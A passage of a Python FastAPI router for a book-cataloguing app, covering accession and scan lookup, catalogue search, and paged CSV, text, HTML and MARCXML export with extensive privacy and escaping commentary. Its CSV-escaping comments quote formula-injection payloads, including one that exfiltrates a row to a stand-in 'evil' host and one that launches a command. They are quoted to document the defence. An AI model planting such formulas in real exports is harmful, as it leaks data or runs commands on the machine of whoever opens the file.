    return AlreadyHeldOut(match=None, book_ids=[])


@router.get("/accession/{code}", response_model=BookOut)
@refuses(404)
def get_book_by_accession(code: str, db: DbSession, current_user: CurrentUser) -> BookOut:
    """The copy whose label carries this accession number.

    What a scanned label resolves through, so it answers what `GET /{book_id}`
    answers: **404 for a copy the caller may not see**, private to somebody
    else or in the trash, never 403, since a 403 would confirm the label
    exists. A string that is not an accession number at all, a mistyped check
    digit included, is 400, the house status for a refused value: that says
    nothing about any Book.

    Declared before `/{book_id}`, which would otherwise take `accession` as an id.
    """
    if not accession.is_accession(code):
        raise HTTPException(status_code=400, detail="Not an accession number")
    book = Shelf.seen_by(db, current_user.id).labelled(code).first(load=Loading.SERIALISED)
    if book is None:
        raise HTTPException(status_code=404, detail="Book not found")
    return book_to_out(book, current_user, db)


@router.get("/scanned", response_model=list[DeskCopyOut])
def get_scanned_copies(
    db: DbSession,
    current_user: CurrentUser,
    code: Annotated[
        str, Query(min_length=1, max_length=SCAN_MAX, description="A scanned label or ISBN, as read")
    ],
) -> list[DeskCopyOut]:
    """The copies a scanned label or ISBN names, for maintenance to open.

    The desk's resolution, `circulation.copies`, so it reads through the Shelf,
    but answering every copy the code names, whatever its ownership and whether
    physical or digital: a record is corrected whatever its status. **A code
    naming nothing this member may see answers the empty list**, as a code
    nobody holds does, so
    the answer never confirms that a private copy exists. An unreadable code is
    400, which says nothing about any Book.

    Not a station route: record editing is a member's (owner, 2026-11-26).
    Declared before `/{book_id}`, which would otherwise take `scanned` as an id.
    """
    try:
        found = circulation.copies(Shelf.seen_by(db, current_user.id), code, lendable=False).copies
    except circulation.UnreadableCode as unreadable:
        raise HTTPException(
            status_code=400,
            detail="That code is no accession number, ISBN or existing number a copy could carry.",
        ) from unreadable
    return desk_copies(found, db, datetime.now(UTC).replace(tzinfo=None))


@router.get("/search", response_model=BookSearchOut)
@refuses(403)
@station_route
async def search_books(
    db: DbSession,
    current_user: CurrentUser,
    q: Annotated[str, Query(min_length=2, max_length=200, description="Title, author or both")],
    limit: Annotated[int, Query(ge=1, le=20)] = 10,
    lang: Annotated[
        Locale | None,
        Query(description="Prefer editions in this language when ranking"),
    ] = None,
    harder: Annotated[
        bool,
        Query(
            description=(
                "Also ask the catalogues too slow for the ordinary deadline. "
                "Ignored when there are none to ask."
            )
        ),
    ] = False,
    only: _Only = None,
) -> BookSearchOut:
    """Free-text search, for adding a book nobody can scan.

    The barcode path covers a book that is physically to hand. This covers the
    rest: a book with no barcode, a damaged one, one printed before ISBNs
    existed, or one being added from a list rather than from the shelf. The
    caller picks a result and the client prefills the form from it, so nothing
    is written until a person confirms.

    **No API key is required.** This used to be Google Books only and was
    hidden entirely from a library that had not configured one, which left
    them with no way at all to add a book by title. Open Library answers
    without a key; Google is merged in on top when one is set, for the blurb
    and the categories its search index carries and Open Library's does not.

    Two segments (`/google/search`) used to guard against this being confused
    with `/{book_id}`; a single one is safe for the same reason `/export` is,
    which is that it is declared first.

    **`harder` also asks the catalogues the ordinary deadline cannot wait for.**
    It is a request rather than an instruction: the server runs the ordinary
    search when this library has no such catalogue enabled, and when the one
    long fan out allowed at a time is already in flight. `asked` and `unasked`
    on the response say what actually happened, so a client never has to infer
    it from what it sent.
    """
    # `lang` is the reader's own language, so a German library searching a
    # German title gets the German printing first. It breaks ties only: an
    # English title still returns the English book.
    #
    # `only` narrows this search alone, as on the lookup above.
    enquiry = (
        catalogue_access.Enquiry.for_a_narrowed_title_search(
            db, member=current_user.username, only=frozenset(only)
        )
        if only
        else catalogue_access.Enquiry.for_a_member_request(db, member=current_user.username)
    )
    found = await enquiry.title_search(q, limit=limit, prefer_language=lang, harder=harder)

    # Both read off what the fan out did rather than off `harder`, which is only
    # what the reader wanted: a harder search runs the ordinary one when the two
    # rosters are equal and when the long slot is taken. `unasked` is computed in
    # `metadata` rather than here, because a query with no usable terms asked
    # nothing and has nothing left to ask, and subtracting `asked` from the
    # roster here cannot tell that from a library whose catalogues are all slow.
    return BookSearchOut(
        matches=_match_rows(found.matches, Vocabulary.seen_by(db, current_user.id).listable()),
        asked=list(found.asked),
        unasked=list(found.unasked),
    )


# ── Export ────────────────────────────────────────────────────────────────────
#
# Declared before /{book_id}: FastAPI matches in declaration order, so the
# reverse order would make this a request for the book with id "export".


#: The file extension each export format is saved under.
#:
#: `marcxml` is the value on the wire and `.xml` is what the file is called: a
#: cataloguer's tools open `.xml`, and `.marcxml` is an extension nothing is
#: registered for. Every other format is named after itself.
_EXPORT_EXTENSIONS: Final[dict[ExportFormat, str]] = {ExportFormat.MARCXML: "xml"}


def _export_pages(db: Session, viewer_id: int, load: Loading) -> Iterator[list[Book]]:
    """This viewer's whole shelf, in pages a writer can serialise and drop.

    **Every item arm of `export_books` walks the shelf through this**, so the
    peak is one page of rows whatever format was asked for. The MARCXML arm
    writes a record per instance and walks instances in `_marcxml_pages`, in
    the same shape and keeping every guarantee below.
    `tests/routers/test_books.py::TestNoExportArmResolvesMoreBooksThanAPage`
    drives every member of `ExportFormat` against both.

    **Every page is a fresh `Shelf.seen_by`**, so the privacy rule is applied
    by construction on each one rather than once on a list that is then sliced.
    A book made private while this runs is gone from every later page, which
    `tests/routers/test_books.py::TestNoExportArmResolvesMoreBooksThanAPage::test_a_book_made_private_ahead_of_the_walk_is_in_no_page`
    is the only arm anywhere to observe: every other one walks a shelf with
    nothing hidden from it, so it cannot tell a walk of the shelf from a walk
    of the table.

    **What applies the rule per page is the fresh execution, not the fresh
    construction, and the difference was measured rather than reasoned.**
    `visible_to` rides in the query's own SQL, so hoisting this call above the
    loop and reusing the object narrows and re-executes exactly the same
    statement: that mutation survived the whole of `test_books.py`. The
    contrast that is real is the one this sentence draws with a list resolved
    once and sliced, and a walk built that way fails the arm above **and**
    three book counting arms. The call stays inside the loop because that is
    what makes the re-execution legible, not because moving it would leak.

    **Walked by `Book.id`, which is unique and immutable, and both of those
    are load bearing.** An export is many reads where it used to be one, so
    the shelf moves underneath it, and what decides whether that is visible is
    the key the walk resumes on:

    * An **offset** counts from the start of a list that has moved. A row
      deleted behind the cursor pulls every later row back one, so the offset
      lands a place past where it left off and the book in between is in no
      page at all.
    * A **mutable** key loses the same book a second way. `PATCH
      /api/books/{book_id}` can retitle a book, so a walk resuming on the
      title writes a book twice when it is retitled behind the cursor and not
      at all when it is retitled ahead of it.

    Both are silent, both answer 200, and a short export that nobody can
    notice is what `docs/decisions.md` refuses under §An oversized MARC file
    is refused. A primary key can do neither: a row that existed when the
    export began and still exists is written exactly once.

    **So every file this route writes is in catalogued order**, which the
    MARCXML arm always was and the CSV and txt arms were not: they sorted by
    title. Sorting by a key and paging on it are the same walk, so keeping
    title order here would be keeping the second bullet above, and
    `tests/routers/test_imports_marc.py::TestTheExportIsPagedRatherThanWhole`
    has the arm that shows what it costs. A spreadsheet sorts a column back in
    one click; a book in no page at all is invisible.

    **No count, which is `Shelf.limited` rather than `Shelf.page`.** The
    measurement and the quadratic it avoids are in that method.

    **The session is still open when this runs, and that is FastAPI's
    arrangement rather than luck.** A `StreamingResponse` body is consumed
    after the route function has returned, and a dependency with `yield` and
    no `dependency_scope` is exited from the request's `AsyncExitStack`, which
    FastAPI closes after the response has been sent rather than before. Making
    `get_db` function scoped would close the session before the first page and
    the second would raise mid body, after a 200.
    `tests/routers/test_imports_marc.py::TestTheExportIsPagedRatherThanWhole`
    drives more than one page through the real ASGI stack, which is what
    covers it.

    **The page size is read here rather than passed in**, so one knob bounds
    every arm and a test that moves it moves all of them together. A MARCXML
    page is the dearest of the four per row: it carries the description in
    `520 $a` as the CSV arm does and wraps every value in XML, so a number
    measured against it is not tight for the other three.
    """
    after: int | None = None
    while True:
        shelf = Shelf.seen_by(db, viewer_id)
        # Narrowed only once there is a row to resume after. A sentinel id
        # standing for "before the first row" would be relying on the primary
        # key never reaching it rather than saying so.
        if after is not None:
            shelf = shelf.where(Book.id > after)
        # Read once per page into a local, because the two uses below have to
        # be the same number: reading the constant twice is how a full page
        # comes to look short, and a short page ends the walk.
        size = marc.EXPORT_PAGE_RECORDS
        books = shelf.limited(size, Book.id.asc(), load=load)
        if not books:
            return
        # Read **before** the page is handed over rather than after it comes
        # back, because the consumer streams and an unknown time passes inside
        # that `yield`. Nothing commits on this session during a response, so
        # nothing expires and the read is safe either way today; this costs a
        # line and stops depending on that.
        cursor = books[-1].id
        short = len(books) < size
        yield books
        # A short page is the last page. A full one costs one more query that
        # comes back empty, which is what a walk with no count pays instead of
        # counting the shelf on every page.
        if short:
            return
        after = cursor


def _marcxml_pages(db: Session, viewer_id: int) -> Iterator[list[marc.InstanceRecord]]:
    """The walk the MARCXML arm hands to `marc.stream`: one record per instance.

    **Its own walk, not `_export_pages`**, because a record is an instance and
    the other arms' row is an item. It keeps that walk's shape and what it
    measured: a fresh `Shelf.seen_by` a page, an immutable key to resume on (the
    instance id here), no count, and a short page ending it. The classes covering
    `_export_pages` reach this arm too, since they drive every `ExportFormat`.

    **A page is `marc.EXPORT_PAGE_RECORDS` items in instance order**, and a full
    one may cut its last instance's items short, so that instance is read again
    whole before the page is handed on and the walk resumes after it. That read
    is one more statement a full page, and its rows grow with the copies of one
    title, which are a handful. **No `Shelf.select` for the instance ids**:
    `tests/routers/test_books.py::TestNoExportArmResolvesMoreBooksThanAPage`
    refuses an export arm a query door, since rows it hands back are outside
    every count there.

    **Privacy is the Shelf's on both statements**, so a record carries only the
    items the requester sees, and an instance none of whose items they see is
    never read. An instance whose last item left the shelf between the two
    statements writes no record, and a page left with none is not handed on:
    `marc.stream` would write an empty chunk for it.

    **`Loading.PUBLISHED`**: the one option that eagerly loads
    `classifications`, the half of a MARC record that makes it worth
    exchanging, and it omits `added_by` and `collection`, household facts a
    catalogue record does not carry. Reading them lazily would be a statement
    per item after the response had begun. It also loads `tags`, which
    `marc.py` never reads: one statement a page doing nothing, and narrowing it
    is another member of `shelf.Loading`.

    It keeps a name of its own because the tests driving the walk alone and the
    one watching the route hand it over unstarted reach it by this name.
    """
    after: int | None = None
    while True:
        # Read once per page into a local: both uses below have to be the same
        # number, and a full page read as short ends the walk early.
        size = marc.EXPORT_PAGE_RECORDS
        items = _items_after(db, viewer_id, after, size)
        if not items:
            return
        short = len(items) < size
        # Read before the page is handed over, for `_export_pages`'s reason.
        after = items[-1].instance_id
        if not short:
            items = _with_the_last_instance_whole(db, viewer_id, items)
        if records := _instance_records(items):
            yield records
        if short:
            return


def _items_after(db: Session, viewer_id: int, after: int | None, size: int) -> list[Book]:
    """Up to `size` items this viewer sees, in instance order, past instance `after`."""
    shelf = Shelf.seen_by(db, viewer_id)
    # Narrowed only once there is an instance to resume after, for
    # `_export_pages`'s reason: a sentinel would rely on the key never reaching it.
    if after is not None:
        shelf = shelf.where(Book.instance_id > after)
    return shelf.limited(size, Book.instance_id.asc(), Book.id.asc(), load=Loading.PUBLISHED)


def _with_the_last_instance_whole(db: Session, viewer_id: int, items: list[Book]) -> list[Book]:
    """A full page with its last instance's items read again, every one this
    viewer sees, since the page's limit may have cut them short."""
    last = items[-1].instance_id
    shelf = Shelf.seen_by(db, viewer_id).where(Book.instance_id == last)
    whole = shelf.all(Book.id.asc(), load=Loading.PUBLISHED)
    return [item for item in items if item.instance_id != last] + whole


def _instance_records(items: list[Book]) -> list[marc.InstanceRecord]:
    """Items ordered by instance, as one record per instance with each item held a holding.

    **The holdings are built here and not in `marc.py`**, which never reads a
    copy column off a Book: `marc.Holding` says why. The record's description is
    read off its first item, since every item of an instance reads the same.

    **`001` is the first item's id, never the instance's** (Q224): both walks
    order an instance's items by id, so it is the lowest one the requester sees.
    An instance id can equal another title's item id, and a migrated instance's
    can name another member's private copy.

    **Only an owned item is a holding**: a library migrating its catalogue out
    would otherwise carry stock it does not have into the next system as held,
    a withdrawn or lost copy, a wanted one or an unconfirmed one from a reading
    history. This app's own import reads each holding back as an owned copy
    (`importing._Copies`). Its title is still described, as the listing still
    shows it.
    """
    return [
        marc.InstanceRecord(
            book=group[0],
            control_number=group[0].id,
            holdings=tuple(
                marc.Holding(
                    item.id,
                    shelving_location=item.location,
                    piece_designation=item.accession,
                    nonpublic_note=item.existing_number,
                )
                for item in group
                if item.ownership == OwnershipStatus.OWNED
            ),
        )
        for _, grouped in groupby(items, key=attrgetter("instance_id"))
        for group in [list(grouped)]
    ]


#: What the export's 200 promises, and it is one media type per format.
#:
#: **Derived from `EXPORT_MEDIA_TYPES` rather than listed**, so a new format
#: is declared by the same line that makes it sendable and the document cannot
#: be short a type while the route sends it.
#:
#: **Which one arrives depends on `?format=`, and OpenAPI cannot say that.**
#: There is no expression for a response content type conditioned on a request
#: parameter, so the honest declaration is every one under 200 with the mapping
#: written into the route description below. Splitting the route, one exact type
#: each, is the only shape that makes it exact and it changes every URL and
#: the client's URL builder to buy exactness in a document.
#:
#: **No schema under each type, which is the OpenAPI 3.1 spelling for opaque
#: bytes** and not an omission: `format: binary` belonged to 3.0 and JSON Schema
#: 2020-12 has no such format, so a media type object with nothing in it is what
#: says "these bytes, unconstrained".
_EXPORT_CONTENT: Final[dict[str, dict[str, Any]]] = {
    media_type.split(";")[0]: {} for media_type in EXPORT_MEDIA_TYPES.values()
}


@router.get(
    "/export",
    # **Both halves, and either one alone is weaker than it reads.** Measured
    # against this worktree's FastAPI: `responses=` alone leaves
    # `application/json` in the 200 **beside** the real types, because FastAPI
    # derives the 200's content from `response_class.media_type` and the
    # default class is `JSONResponse`; `response_class=StreamingResponse` alone
    # declares no content at all, trading a wrong promise for none.
    # `Response.media_type` is `None`, so the plain class contributes nothing
    # and the dictionary is left as the whole answer.
    #
    # **The handler stays annotated `-> StreamingResponse`**, which is load
    # bearing:
    # `tests/routers/test_auth.py::TestARouteThatSendsNoBodyDocumentsNone`
    # selects the routes it forbids content to by the return **annotation**
    # being exactly `Response`, so this does not recruit the route into a rule
    # that says the opposite.
    response_class=Response,
    responses={
        200: {
            "content": _EXPORT_CONTENT,
            "headers": downloads.DOWNLOAD_DISPOSITION,
        }
    },
)
@refuses(403)
def export_books(
    db: DbSession,
    current_user: CurrentUser,
    format: Annotated[ExportFormat, Query()] = ExportFormat.CSV,
) -> StreamingResponse:
    """The shelf this member can see, as a file.

    **CSV is `text/csv`, plain text is `text/plain`, HTML is `text/html` and
    MARCXML is `application/marcxml+xml`.** All are declared for the 200
    because the document has no way to say which of them `?format=` selects.

    **Rationed, and the schema does not say so.** The refusal is a 429 carrying
    `Retry-After`. It is not declared here because this document declares a
    refusal only where it declares one for every operation that can answer
    it: a 401, a 403 or a 404, derived in `refusals.py` from what each route
    runs, and nothing else. So declaring a 429 here alone would make this
    refusal look deliberate and every other operation's look accidental, which
    is a decision about the whole error surface rather than about this route.
    `docs/decisions.md` records that reasoning, having refused the same move
    once already, and
    `tests/test_errors.py::TestTheDocumentDeclaresNoOtherRefusal` is what this
    paragraph rests on rather than a reader's memory of it. The mechanism behind
    the refusal is shared by every route in `ratelimit.py`, so what would make
    declaring it honest is declaring it at all of them. The counter is not:
    this route has its own, for the reason `ratelimit.EXPORT_LIMIT` gives.

    **MARCXML needs library mode and the other three do not.** A CSV export is a
    household reading its own shelf in a spreadsheet. A MARC record is a
    catalogue record handed to another institution, which is what library mode
    is for, and offering it everywhere would put a format nobody in a household
    can use in front of everybody. Enforced here rather than by hiding the menu
    entry: disabling a control in the browser is advice to one client, which is
    the sentence `routers/public.py` already states about the public catalogue.

    **403, not 404.** The route exists and the member may call it; the format
    is switched off. That is the same answer registration gives when it is
    closed, and there is nothing to conceal: `GET /api/settings/features`
    already tells any caller whether library mode is on.
    """
    # **In the body, and the reason is not the one `ratelimit.py`'s docstring
    # gives.** That one is about a key the body has to be parsed to know, and
    # this key is `current_user.username`, which a dependency can see.
    #
    # The reason here is ordering, and it is narrower than "never a dependency",
    # which is what this comment said first and is wrong. Measured against this
    # worktree's FastAPI, a path operation dependency is inserted at the
    # **front** of the route's dependency list, ahead of the endpoint's own
    # parameters. So a charge placed there runs before authentication **unless
    # the charging dependency itself depends on the authenticating one**, in
    # which case FastAPI solves that first and a caller with no session gets 401.
    # `auth.get_current_user` returns a `User` or raises and never returns
    # `None`, so no shape of that dependency is satisfied by an absent session.
    #
    # **That narrowing is this route's, because authentication is its only
    # gate.** Where the gate is authorisation the safe shape is a charge that
    # depends on whichever dependency refuses, and depending on the
    # authenticator alone charges a member who is then answered 403:
    # `routers/backup.download_backup` carries that measurement at its own site.
    # Both shapes were compiled and driven: keyed on `CurrentUser` a dependency
    # answers 401 and never counts, and keyed on `client_address`, which needs no
    # session and is therefore the shape somebody reaches for, it answers 429
    # with the authentication never run.
    #
    # **That second shape is an oracle and a free denial.** A 429 keyed on a
    # username tells a caller with no session that the username exists and has
    # been active inside the window, and the same caller can spend a member's
    # budget without holding one. The body is where the question cannot arise at
    # all, which is why the call is here rather than in a dependency that would
    # be equally safe today and one edit from not being.
    # `TestTheExportDoorIsRationed::test_a_caller_with_no_session_is_401_and_spends_nothing`,
    # in `tests/test_ratelimit.py`, is that claim rather than this paragraph.
    #
    # **Keyed on the authenticated username, never `client_address`.** Behind the
    # reverse proxy this app is documented to sit behind, an address key collapses
    # a household into one bucket, and `Retry-After` is computed from that
    # bucket's first hit, so a shared bucket tells one member when another last
    # exported.
    #
    # **Charged before the library mode gate below**, so a member probing MARCXML
    # with the flag off spends their own export budget. That is self denial and
    # nothing else: `GET /api/settings/features` answers `library_mode` to a
    # caller with no token at all, so there is no oracle here to buy.
    export_limiter.check(current_user.username)

    extension = _EXPORT_EXTENSIONS.get(format, format.value)
    filename = f"endpaper-export-{downloads.datestamp()}.{extension}"

    if format is ExportFormat.MARCXML:
        if not settings_store.library_mode(db):
            raise HTTPException(
                status_code=status.HTTP_403_FORBIDDEN,
                detail="MARC export is a library mode feature.",
            )
        return StreamingResponse(
            # **Paged, and the page is what bounds this route.** The shelf
            # is never in memory whole: `_marcxml_pages` fetches
            # `marc.EXPORT_PAGE_RECORDS` items at a time and `marc.stream`
            # writes one page of XML at a time, so the peak is a page of each
            # at any shelf size. The library in library mode is the deployment
            # with the most books, and an ordinary account reaches this arm, so
            # materialising every one of them is the case to avoid. Every arm
            # below walks the same
            # pages: none is gated by library mode, so an ordinary account
            # reaches them, which made them the worse case. What
            # this constant is, and what refusing and truncating would each
            # have cost, is at `marc.EXPORT_PAGE_RECORDS`.
            marc.stream(_marcxml_pages(db, current_user.id)),
            media_type=EXPORT_MEDIA_TYPES[format],
            headers=downloads.attachment(filename),
        )

    writers = {ExportFormat.CSV: _csv_chunks, ExportFormat.TXT: _text_chunks, ExportFormat.HTML: _html_chunks}
    chunks = writers[format](db, current_user.id)

    # Handed over unstarted. Both are generator functions, so the shelf is not
    # read until the transport pulls the body, and neither holds more than the
    # page it is writing.
    return StreamingResponse(
        chunks,
        media_type=EXPORT_MEDIA_TYPES[format],
        headers=downloads.attachment(filename),
    )


def _drain(buffer: io.StringIO) -> str:
    """Everything written since the last drain, and reset the buffer.

    One buffer reused across pages rather than one per page: the peak is a
    page of text, which is what the paging is for, and a fresh `csv.writer`
    each time would be a second place the dialect is decided.
    """
    text = buffer.getvalue()
    buffer.seek(0)
    buffer.truncate(0)
    return text


def _csv_chunks(db: Session, viewer_id: int) -> Iterator[str]:
    """The CSV export, one chunk a page.

    The header is yielded before the first page, so an empty shelf still
    downloads a file a spreadsheet can open rather than nothing at all.
    """
    # **Streaming buys the bound with a truncation, and the exporting member
    # induces it with no privilege.** The status line goes out before page
    # one, so a failure at page k is a 200 that ends early. `database is
    # locked` mid walk truncates rather than answering 500: it takes a write held
    # past `database.py`'s five second `busy_timeout`, which that module names
    # as an import, a restore or emptying the trash, so an import in one tab
    # beside an export in another is the reproduction. The MARCXML arm
    # took that trade on the artefact self invalidating, an unclosed
    # `<collection>` being refused by every parser. **A short CSV is a valid
    # CSV**, and `routers/imports.py::/csv` is what reads this file back, so
    # here it is member data lost on the backup path. The chunked terminator
    # is the only signal left, `docs/security.md` documents this app behind a
    # reverse proxy, and whether one restores that signal here is
    # **unmeasured**. Do not buffer the file back to get a better one: the
    # peak this paging removed is what that costs.
    buffer = io.StringIO()
    writer = csv.writer(buffer)
    writer.writerow(
        [
            "Title",
            "Author",
            "ISBN",
            "ISBN13",
            "Publisher",
            "Year",
            "Pages",
            "Description",
            "Tags",
            "My Status",
            "Rating",
            "Date Read",
            "Date Added",
            "Added By",
            "Format",
            "Condition",
            "Location",
            "Collection",
            "Purchase Price",
            "Purchase Currency",
            "Purchased On",
            "Purchased From",
            "Acquisition",
        ]
    )
    yield _drain(buffer)

    for books in _export_pages(db, viewer_id, Loading.EXPORTED):
        # Batched per page rather than queried per book, and empty costs no
        # statement. `status_of` is what applies "absence means unread", so
        # the writer below reads a value for every row rather than a default
        # per cell. Per page rather than over the whole shelf, because a map
        # of every row's status is the same unbounded thing the page bounds.
        statuses = Reading.by(db, viewer_id).of([book.id for book in books])
        for book in books:
            # This member's own row, or None where they never touched the
            # book. Free: `statuses` was batched for this page above, so the
            # rating and the read date cost no statement. Without them a
            # member who exports and imports their own shelf loses every
            # rating and every read date, which is data the importer has
            # always been able to read back.
            rating, read_on = _reading_cells(statuses, book.id)

            # **Every cell goes through `_csv_safe`, with no exceptions and no
            # list of them.** Exempting a column because its type or validator
            # makes a leading `=` impossible fails in two ways. First, a list of
            # such columns can hold one that is not, which ships a live formula.
            # Second, the argument names the validator at the **API**, where
            # `backup._parse_row` inserts a restored archive through Core: it
            # coerces the temporal columns and nothing else, and SQLite is
            # dynamically typed, so `books.year` will hold `=cmd|'/c calc'!A1`
            # and read it back as that string. The admin who restores is not
            # the member who later opens the export.
            #
            # Escaping unconditionally costs nothing, because `_csv_safe` only
            # touches a value that would otherwise be executed: no year, price,
            # date, status or enum value **that a validated write produces**
            # gains a character. The ones that do are what this is for.
            # `test_books.py::TestNoCellOfTheCsvExportSkipsTheEscape` reads this call's
            # own arguments and fails on any cell that is not a `_csv_safe`
            # call, which is a rule with nothing in it to keep in step.
            writer.writerow(
                [
                    _csv_safe(book.title),
                    _csv_safe(book.author),
                    _csv_safe(book.isbn),
                    # The same expression as the column before it, and the
                    # column earns its place as a **label** rather than as
                    # data. `instances.isbn` holds an ISBN-13 on every path that
                    # validates, so a receiving tool that maps a bare `ISBN`
                    # column onto its ISBN-10 slot now has one that says which
                    # form it got. It is a claim about the cell rather than a
                    # guarantee: a restored archive writes this column through
                    # Core, which check digits nothing.
                    _csv_safe(book.isbn),
                    _csv_safe(book.publisher),
                    _csv_safe(book.year),
                    _csv_safe(book.page_count),
                    _csv_safe(book.description),
                    _csv_safe("; ".join(tag.name for tag in book.tags)),
                    _csv_safe(statuses.status_of(book.id)),
                    _csv_safe(rating),
                    _csv_safe(read_on),
                    _csv_safe(_added_on(book)),
                    _csv_safe(_added_by(book)),
                    _csv_safe(book.format),
                    _csv_safe(book.condition),
                    _csv_safe(book.location),
                    # The name, not the id: an export is read by people, and a
                    # foreign key means nothing in a spreadsheet. Through
                    # `_csv_safe` like every other member-supplied cell,
                    # because a collection is named by a member.
                    _csv_safe(book.collection.name if book.collection else ""),
                    # Back to major units for the export. A spreadsheet column
                    # of cents is not what anybody means by "what did this
                    # cost", and an export is read by people, not by us.
                    _csv_safe(_price_column(book.purchase_price_minor)),
                    _csv_safe(book.purchase_currency),
                    _csv_safe(book.purchased_at.isoformat() if book.purchased_at else ""),
                    _csv_safe(book.purchase_source),
                    _csv_safe(book.acquisition),
                ]
            )
        yield _drain(buffer)


def _reading_cells(statuses: Records, book_id: int) -> tuple[int | None, str | None]:
    """The CSV export's rating and read date, off this member's own row, or
    None where they never touched the book."""
    reading = statuses.get(book_id)
    if reading is None:
        return None, None
    return reading.rating, reading.finished_at.date().isoformat() if reading.finished_at else None


def _text_chunks(db: Session, viewer_id: int) -> Iterator[str]:
    """The `txt` export, one chunk a page.

    The blank line between two records belongs to the pair rather than to
    either one, so it leads every chunk after the first. A trailing separator
    instead would put an empty record at the end of every file.
    """
    # Truncates the same way `_csv_chunks` does, for the same reason; that
    # comment is the one home. No importer reads this format back.
    separator = ""
    for books in _export_pages(db, viewer_id, Loading.EXPORTED):
        # Batched per page, for the reason `_csv_chunks` states.
        statuses = Reading.by(db, viewer_id).of([book.id for book in books])
        blocks: list[str] = []
        for book in books:
            # **Every value goes through `_one_line`, with no exceptions and no
            # list of them**, exactly as every CSV cell goes through
            # `_csv_safe`. A record here is lines, and a line is `Label: value`,
            # so a value carrying a newline writes a line of its own: a
            # description ending `\nAdded By: someone else` forges the one field
            # in this file that says who owns a row. `_csv_safe` does not help,
            # because the lead is not at the start of the value, it is at the
            # start of a line inside it.
            #
            # `test_books.py::TestNoLineOfTheTextExportSkipsTheFlattening` reads
            # this list's own elements and fails on any value that is not a
            # `_one_line` call, so there is nothing here to keep in step.
            blocks.append(
                "\n".join(
                    [
                        f"Title: {_one_line(book.title)}",
                        f"Author: {_one_line(book.author)}",
                        f"ISBN: {_one_line(book.isbn)}",
                        f"Publisher: {_one_line(book.publisher)}",
                        f"Year: {_one_line(book.year)}",
                        f"Tags: {_one_line('; '.join(tag.name for tag in book.tags))}",
                        f"My Status: {_one_line(statuses.status_of(book.id))}",
                        f"Date Added: {_one_line(_added_on(book))}",
                        f"Added By: {_one_line(_added_by(book))}",
                        f"Description: {_one_line(book.description)}",
                    ]
                )
            )
        yield separator + "\n\n".join(blocks)
        separator = "\n\n"


#: The page around the rows, inline because the file has to open offline.
#:
#: **The policy is the half of "no script, nothing fetched" a browser
#: enforces.** `default-src 'none'` refuses any script, image, font or frame the
#: file could name, so a value that somehow escaped `_html_safe` still could not
#: run a script or load a resource. It does not reach a form's target or a base
#: URL, so `form-action` and `base-uri` are named; it does not reach navigation
#: either, and nothing here covers a link a reader clicks or a `<meta>` refresh.
#: `style-src 'unsafe-inline'` admits the one `<style>` below and nothing else.
#: A file opened from disk carries no response header, so the `<meta>` is the
#: only place a policy can live.
_HTML_HEAD: Final = """<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta http-equiv="Content-Security-Policy"
content="default-src 'none'; style-src 'unsafe-inline'; form-action 'none'; base-uri 'none'">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Endpaper export</title>
<style>
body{font:15px/1.45 system-ui,sans-serif;margin:2rem;color:#1d1d1f;background:#fff}
table{border-collapse:collapse;width:100%}
th,td{text-align:left;vertical-align:top;padding:.4rem .6rem;border-bottom:1px solid #ddd}
th{background:#f4f1ea}
@media (prefers-color-scheme:dark){
body{color:#eee;background:#161616}th{background:#2a2622}th,td{border-color:#333}
}
</style>
</head>
<body>
<table>
<thead><tr>
<th>Title</th><th>Author</th><th>Year</th><th>ISBN</th><th>Location</th><th>My Status</th>
</tr></thead>
<tbody>
"""

_HTML_TAIL: Final = "</tbody>\n</table>\n</body>\n</html>\n"


def _html_chunks(db: Session, viewer_id: int) -> Iterator[str]:
    """The `html` export, one chunk a page, between a head and a tail.

    **Six columns, fewer than CSV or txt, and that is deliberate**: title,
    author, year, ISBN, location and the viewer's status. The page is one a
    person reads or hands to somebody, so it carries what finds a book on a
    shelf and leaves out the prices, descriptions, tags and bookkeeping a
    spreadsheet wants.
    The rows are the other formats' rows, from the same `_export_pages` walk.

    **No covers, by either route.** One by URL is either this server's
    `/covers/` route, behind sign in and out of reach of the person handed
    the file, or a third party's, which would learn who opened the page;
    the page's own policy refuses both. One embedded as data is up to
    `covers.MAX_COVER_BYTES` a book, a third more as base64, so a thousand
    books could reach gigabytes. `TestTheHtmlExport` refuses `src` and the
    other fetching attributes it lists, so an `<img>` cover fails it; a CSS
    `url()` is left to the policy.

    The head is yielded before the first page, so an empty shelf still
    downloads a page that opens, with its headings and no rows.
    """
    # Truncates the same way `_csv_chunks` does, for the same reason; that
    # comment is the one home. A truncated page is an unclosed `<tbody>`, which
    # a browser renders without complaint, so it is the CSV arm's case rather
    # than the MARCXML arm's.
    yield _HTML_HEAD
    for books in _export_pages(db, viewer_id, Loading.EXPORTED):
        # Batched per page, for the reason `_csv_chunks` states.
        statuses = Reading.by(db, viewer_id).of([book.id for book in books])
        rows: list[str] = []
        for book in books:
            values = (
                book.title,
                book.author,
                book.year,
                book.isbn,
                book.location,
                statuses.status_of(book.id),
            )
            # **Escaped where the cell is written rather than per value**, so a
            # column added to the tuple above is escaped by the line that adds
            # it to the row. A title comes from an outside catalogue, and a
            # restored archive writes every column through Core, so no column is
            # trusted to be free of markup.
            rows.append("<tr>" + "".join(f"<td>{_html_safe(value)}</td>" for value in values) + "</tr>\n")
        yield "".join(rows)
    yield _HTML_TAIL


def _html_safe(value: object) -> str:
    """A value as text inside an HTML element, never as markup.

    `quote=True` escapes both quote characters as well. No value is written into
    an attribute today; escaping them costs a few bytes and means a later column
    written into one does not need a second rule.
    """
    return html.escape("" if value is None else str(value), quote=True)


#: Characters that make a spreadsheet treat a cell as a formula rather than as
#: text. Tab and carriage return are here because Excel strips them and then
#: reads whatever follows, so a value beginning "\t=cmd..." executes too.
_FORMULA_LEAD: Final = ("=", "+", "-", "@", "\t", "\r")


def _csv_safe(value: object) -> str:
    """Neutralise a cell that a spreadsheet would run as a formula.

    **Applied to every cell of the CSV export, typed columns included**, and
    the caller carries the reason: a validated write cannot produce a value
    this touches, and a restored archive is not a validated write.

    Most of those columns are member-supplied: titles, authors, publishers,
    descriptions, shelf locations and **tag names**. Tags are library wide, so
    a tag put on a public book reaches every other member's export.
    `=HYPERLINK("http://evil/?d="&A1,"ok")` in a title exfiltrates the row when
    an admin opens the file, and `=cmd|'/c calc'!A1` is the older trick.
    `csv.writer` quotes for CSV correctness and does nothing about this.

    A leading apostrophe is the conventional fix: Excel and LibreOffice both
    treat the cell as text and hide the character. It is applied only to values
    that would otherwise be executed, so an ordinary title is untouched.
